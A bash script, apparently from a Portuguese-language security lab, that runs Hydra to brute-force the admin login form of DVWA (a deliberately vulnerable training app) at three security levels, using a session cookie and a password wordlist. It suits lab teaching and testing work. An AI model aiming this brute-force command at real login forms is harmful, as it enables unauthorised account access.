#!/usr/bin/env bash
# Cenários 1 a 3: brute force ao formulário /vulnerabilities/brute/ da DVWA.
#
# Uso:  PHPSESSID=<valor> ./scripts/dvwa-hydra.sh low|medium|high [lista]
#   lista por omissão: wordlists/passwords.txt (150 entradas, "password" na posição 75)
#   para o vídeo:      wordlists/curta.txt     (18 entradas, "password" na posição 10)
#
# Nota (Hydra 9.6): a condição F= tem de ser o ÚLTIMO campo, depois do H=.
set -euo pipefail

NIVEL="${1:?Indique o nível: low, medium ou high}"
LISTA="${2:-wordlists/passwords.txt}"
ALVO="${ALVO:-127.0.0.1}"
: "${PHPSESSID:?Defina primeiro: export PHPSESSID=<valor copiado do browser>}"

case "$NIVEL" in low|medium|high) ;; *) echo "Nível inválido: $NIVEL" >&2; exit 1 ;; esac

FORM="/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login"
FORM+=":H=Cookie\: PHPSESSID=${PHPSESSID}; security=${NIVEL}"
FORM+=":F=Username and/or password incorrect."

echo "[lab] Alvo: ${ALVO} | nível: ${NIVEL} | lista: ${LISTA} ($(wc -l < "$LISTA") entradas)"
time hydra -l admin -P "$LISTA" -V -f -t 4 "$ALVO" http-get-form "$FORM"
